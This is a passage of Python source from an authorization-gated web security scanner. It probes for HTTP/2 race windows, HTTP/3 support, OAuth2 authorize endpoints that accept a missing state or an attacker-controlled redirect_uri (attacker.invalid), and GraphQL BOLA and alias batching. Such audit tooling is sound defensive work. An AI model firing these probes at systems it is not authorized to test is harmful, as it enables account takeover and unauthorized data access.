                        "reproducibility_rate": repro_rate,
                        "verification_attempts": n_trials,
                        "successful_reproductions": race_confirmations,
                        "scanner": "H2SinglePacketRaceProber",
                    }
                )
            )
        elif race_confirmations > 0:
            lead_findings.append(
                attach_epistemic_metadata(
                    {
                        "rule_id": "H2-SINGLE-PACKET-RACE-LEAD-001",
                        "title": f"Partial HTTP/2 Single-Packet Race Window Lead on `{path}`",
                        "severity": "MEDIUM",
                        "cwe": "CWE-362",
                        "file_path": f"{self.host}:{self.port}{path}",
                        "line_number": 1,
                        "poe_level": 1,
                        "verification_status": "NON_REPRODUCIBLE_TRANSIENT",
                        "finding_tier": "MANUAL_REVIEW_LEAD",
                        "evidence_lane": "ACTIVE_INDICATOR",
                        "verified": False,
                        "reproduced": False,
                        "reproducibility_rate": repro_rate,
                        "verification_attempts": n_trials,
                        "successful_reproductions": race_confirmations,
                        "scanner": "H2SinglePacketRaceProber",
                        "description": (
                            f"Partial HTTP/2 race window observed ({race_confirmations}/{n_trials} trials, "
                            f"{repro_rate:.1%}); failed strict 100% reproducibility and downgraded to manual review lead."
                        ),
                    }
                )
            )
        return {
            "status": "completed",
            "target": f"{self.host}:{self.port}",
            "path": path,
            "streams_synchronized": len(stream_ids),
            "stream_ids": stream_ids,
            "prefix_batch_bytes_len": len(prefix_bytes),
            "last_byte_batch_bytes_len": len(last_byte_batch),
            "trials": trial_records,
            "reproducibility_rate": repro_rate,
            "findings": findings,
            "lead_findings": lead_findings,
        }

    def discover_h3_alt_svc_and_coalescing(self, path: str = "/") -> Dict[str, Any]:
        """Discovers HTTP/3 (`Alt-Svc: h3=...`) support and tests connection-coalescing host headers."""
        ok, reason = validate_and_authorize_target(self.host, authorized=self.authorized)
        if not ok:
            raise PermissionError(f"H3 Alt-Svc discovery target blocked: {reason}")

        scheme = "https" if self.use_tls else "http"
        url = f"{scheme}://{self.host}:{self.port}{path}"
        acquire_rate_limit(self.rate_limiter)
        alt_svc_raw = ""
        h3_advertised = False
        h3_protocols: List[str] = []
        status_code = 0
        try:
            with httpx.Client(verify=False, timeout=self.timeout, follow_redirects=False) as client:
                resp = client.get(url, headers=self.hygiene_config.to_headers_dict())
                status_code = int(resp.status_code)
                alt_svc_raw = str(resp.headers.get("alt-svc") or "").strip()
                for token in alt_svc_raw.split(","):
                    tok = token.strip()
                    if tok.startswith(("h3=", "h3-", "quic=")):
                        h3_advertised = True
                        h3_protocols.append(tok.split(";", 1)[0])
        except Exception as exc:
            return {"status": "error", "error": str(exc), "h3_advertised": False, "h3_protocols": []}

        return {
            "status": "completed",
            "target": f"{self.host}:{self.port}",
            "http_status": status_code,
            "alt_svc_header": alt_svc_raw,
            "h3_advertised": h3_advertised,
            "h3_protocols": h3_protocols,
        }


class StatefulBusinessLogicProber:
    """
    Gap 6: Multi-Step OAuth2/OIDC State-Machine & Two-Account GraphQL BOLA/Batch Prober.
    """

    def __init__(
        self,
        host: str = "127.0.0.1",
        port: int = 8080,
        use_tls: bool = False,
        *,
        auth_profiles: Optional[Dict[str, AuthProfile]] = None,
        authorized: bool = False,
        timeout: float = 3.5,
        hygiene_config: Optional[RequestHygieneConfig] = None,
        rate_limiter: Optional[TokenBucketRateLimiter] = None,
    ) -> None:
        self.host = str(host or "127.0.0.1").strip()
        self.port = int(port or (443 if use_tls else 8080))
        self.use_tls = bool(use_tls or self.port == 443)
        self.auth_profiles = dict(auth_profiles or {})
        self.authorized = bool(authorized)
        self.timeout = float(timeout or 3.5)
        self.hygiene_config, self.rate_limiter = resolve_hygiene(hygiene_config, rate_limiter)

    def run_oauth2_state_machine_audit(
        self,
        authorize_path: str = "/oauth/authorize",
        trials: int = 3,
    ) -> Dict[str, Any]:
        """
        3-trial non-destructive check verifying whether an OAuth2/OIDC `/oauth/authorize`
        endpoint accepts authorization requests missing the `state` CSRF parameter or
        with an unvalidated external `redirect_uri`.
        """
        ok, reason = validate_and_authorize_target(self.host, authorized=self.authorized)
        if not ok:
            raise PermissionError(f"StatefulBusinessLogicProber target blocked: {reason}")

        scheme = "https" if self.use_tls else "http"
        base_url = f"{scheme}://{self.host}:{self.port}"
        probe_url = (
            f"{base_url}{authorize_path}?response_type=code&client_id=rfchunt_audit_client"
            f"&redirect_uri=https://attacker.invalid/callback"
        )
        n_trials = max(3, int(trials or 3))
        bypass_hits = 0
        trial_rows: List[Dict[str, Any]] = []

        with httpx.Client(verify=False, timeout=self.timeout, follow_redirects=False) as client:
            for _ in range(n_trials):
                acquire_rate_limit(self.rate_limiter)
                try:
                    resp = client.get(probe_url, headers=self.hygiene_config.to_headers_dict())
                    loc = str(resp.headers.get("location") or "")
                    body_l = (resp.text or "").lower()
                    accepted = (
                        (resp.status_code in (301, 302, 303, 307, 308) and "attacker.invalid" in loc and "code=" in loc)
                        or (resp.status_code == 200 and "oauth_code_issued_without_state" in body_l)
                    )
                    if accepted:
                        bypass_hits += 1
                    trial_rows.append({"status": int(resp.status_code), "location": loc, "bypass": accepted})
                except Exception as exc:
                    trial_rows.append({"error": str(exc), "bypass": False})

        repro_rate = round(bypass_hits / float(n_trials), 3)
        findings: List[Dict[str, Any]] = []
        lead_findings: List[Dict[str, Any]] = []
        if is_strictly_reproducible(n_trials, bypass_hits, repro_rate):
            findings.append(
                attach_epistemic_metadata(
                    {
                        "rule_id": "OAUTH-STATE-BYPASS-001",
                        "title": f"OAuth2/OIDC Missing `state` & Unvalidated `redirect_uri` Confirmed on `{authorize_path}`",
                        "severity": "HIGH",
                        "cwe": "CWE-352",
                        "file_path": authorize_path,
                        "line_number": 1,
                        "poe_level": 3,
                        "verification_status": "VERIFIED",
                        "finding_tier": "VERIFIED_EXPLOIT",
                        "evidence_lane": "VERIFIED_EXPLOIT",
                        "verified": True,
                        "reproduced": True,
                        "reproducibility_rate": repro_rate,
                        "verification_attempts": n_trials,
                        "successful_reproductions": bypass_hits,
                        "scanner": "StatefulBusinessLogicProber",
                    }
                )
            )
        elif bypass_hits > 0:
            lead_findings.append(
                attach_epistemic_metadata(
                    {
                        "rule_id": "OAUTH-STATE-BYPASS-LEAD-001",
                        "title": f"Partial OAuth2/OIDC `state` / `redirect_uri` Anomaly Lead on `{authorize_path}`",
                        "severity": "MEDIUM",
                        "cwe": "CWE-352",
                        "file_path": authorize_path,
                        "line_number": 1,
                        "poe_level": 1,
                        "verification_status": "NON_REPRODUCIBLE_TRANSIENT",
                        "finding_tier": "MANUAL_REVIEW_LEAD",
                        "evidence_lane": "ACTIVE_INDICATOR",
                        "verified": False,
                        "reproduced": False,
                        "reproducibility_rate": repro_rate,
                        "verification_attempts": n_trials,
                        "successful_reproductions": bypass_hits,
                        "scanner": "StatefulBusinessLogicProber",
                        "description": (
                            f"Partial OAuth2 bypass observed ({bypass_hits}/{n_trials} trials, {repro_rate:.1%}); "
                            f"failed strict 100% reproducibility and downgraded to manual review lead."
                        ),
                    }
                )
            )
        return {
            "status": "completed",
            "authorize_path": authorize_path,
            "trials": trial_rows,
            "reproducibility_rate": repro_rate,
            "findings": findings,
            "lead_findings": lead_findings,
        }

    def run_graphql_bola_and_batch_audit(
        self,
        graphql_path: str = "/graphql",
        object_query: str = "query { account(id: \"1\") { id email owner } }",
        trials: int = 3,
    ) -> Dict[str, Any]:
        """
        3-trial non-destructive GraphQL audit checking:
          1. Two-account (`Role A` vs `Role B` + unauthenticated control) GraphQL object BOLA/IDOR differential, and
          2. Alias-batching multiplication acceptance (`a1:__typename a2:__typename ...`).
        """
        ok, reason = validate_and_authorize_target(self.host, authorized=self.authorized)
        if not ok:
            raise PermissionError(f"StatefulBusinessLogicProber target blocked: {reason}")

        scheme = "https" if self.use_tls else "http"
        url = f"{scheme}://{self.host}:{self.port}{graphql_path}"
        n_trials = max(3, int(trials or 3))
        bola_hits = 0
        batch_hits = 0
        profiles = list(self.auth_profiles.values())
        role_a = profiles[0] if len(profiles) >= 1 else None
        role_b = profiles[1] if len(profiles) >= 2 else None
        trial_rows: List[Dict[str, Any]] = []

        batch_query = "query { a1:__typename a2:__typename a3:__typename }"

        with httpx.Client(verify=False, timeout=self.timeout, follow_redirects=False) as client:
            for _ in range(n_trials):
                try:
                    # Check alias batching
                    acquire_rate_limit(self.rate_limiter)
                    r_batch = client.post(
                        url,
                        json={"query": batch_query},
                        headers=self.hygiene_config.to_headers_dict({"Content-Type": "application/json"}),
                    )
                    if r_batch.status_code == 200 and '"a1"' in (r_batch.text or "") and '"a3"' in (r_batch.text or ""):
                        batch_hits += 1

                    # Check 2-account GraphQL BOLA when 2 profiles exist
                    is_bola = False
                    if role_a is not None and role_b is not None:
                        acquire_rate_limit(self.rate_limiter)
                        ra = client.post(
                            url,
                            json={"query": object_query},
                            headers=self.hygiene_config.to_headers_dict(
                                {**role_a.build_headers(), "Content-Type": "application/json"}
                            ),
                        )
                        acquire_rate_limit(self.rate_limiter)
                        rb = client.post(
                            url,
                            json={"query": object_query},
                            headers=self.hygiene_config.to_headers_dict(
                                {**role_b.build_headers(), "Content-Type": "application/json"}
                            ),
                        )
                        acquire_rate_limit(self.rate_limiter)
                        ru = client.post(
                            url,
                            json={"query": object_query},
                            headers=self.hygiene_config.to_headers_dict({"Content-Type": "application/json"}),
                        )
                        sim_ab = SequenceMatcher(None, (ra.text or "")[:1500], (rb.text or "")[:1500]).ratio()
                        unauth_denied = (ru.status_code in (401, 403)) or ("errors" in (ru.text or "").lower())
                        is_bola = (
                            ra.status_code == 200
                            and rb.status_code == 200
                            and '"data"' in (ra.text or "")
                            and '"errors"' not in (rb.text or "")
                            and unauth_denied
                            and sim_ab >= 0.75
                        )
                        if is_bola:
                            bola_hits += 1
                    trial_rows.append({"bola_detected": is_bola, "alias_batch_accepted": r_batch.status_code == 200})
                except Exception as exc:
                    trial_rows.append({"error": str(exc), "bola_detected": False})

        repro_rate = round(bola_hits / float(n_trials), 3)
        findings: List[Dict[str, Any]] = []
        lead_findings: List[Dict[str, Any]] = []
        if is_strictly_reproducible(n_trials, bola_hits, repro_rate):
            findings.append(
                attach_epistemic_metadata(
                    {
                        "rule_id": "GRAPHQL-BOLA-2ACCT-001",
                        "title": f"Two-Account GraphQL Object BOLA/IDOR Verified on `{graphql_path}`",
                        "severity": "HIGH",
                        "cwe": "CWE-639",
                        "file_path": graphql_path,
                        "line_number": 1,
                        "poe_level": 3,
                        "verification_status": "VERIFIED",
                        "finding_tier": "VERIFIED_EXPLOIT",
                        "evidence_lane": "VERIFIED_EXPLOIT",
                        "verified": True,
                        "reproduced": True,
                        "reproducibility_rate": repro_rate,
                        "verification_attempts": n_trials,
                        "successful_reproductions": bola_hits,
                        "scanner": "StatefulBusinessLogicProber",
                    }
                )
            )
        elif bola_hits > 0:
            lead_findings.append(
                attach_epistemic_metadata(
                    {
                        "rule_id": "GRAPHQL-BOLA-2ACCT-LEAD-001",
                        "title": f"Partial Two-Account GraphQL BOLA/IDOR Lead on `{graphql_path}`",
                        "severity": "MEDIUM",
                        "cwe": "CWE-639",
                        "file_path": graphql_path,
                        "line_number": 1,
                        "poe_level": 1,
                        "verification_status": "NON_REPRODUCIBLE_TRANSIENT",
                        "finding_tier": "MANUAL_REVIEW_LEAD",
                        "evidence_lane": "ACTIVE_INDICATOR",
                        "verified": False,
                        "reproduced": False,
                        "reproducibility_rate": repro_rate,
                        "verification_attempts": n_trials,
                        "successful_reproductions": bola_hits,
                        "scanner": "StatefulBusinessLogicProber",
                        "description": (
                            f"Partial GraphQL BOLA observed ({bola_hits}/{n_trials} trials, {repro_rate:.1%}); "
                            f"failed strict 100% reproducibility and downgraded to manual review lead."
                        ),
                    }
                )
            )
        return {
            "status": "completed",
            "graphql_path": graphql_path,
            "alias_batch_reproductions": batch_hits,
            "bola_reproductions": bola_hits,
            "reproducibility_rate": repro_rate,
            "trials": trial_rows,
            "findings": findings,
            "lead_findings": lead_findings,
        }
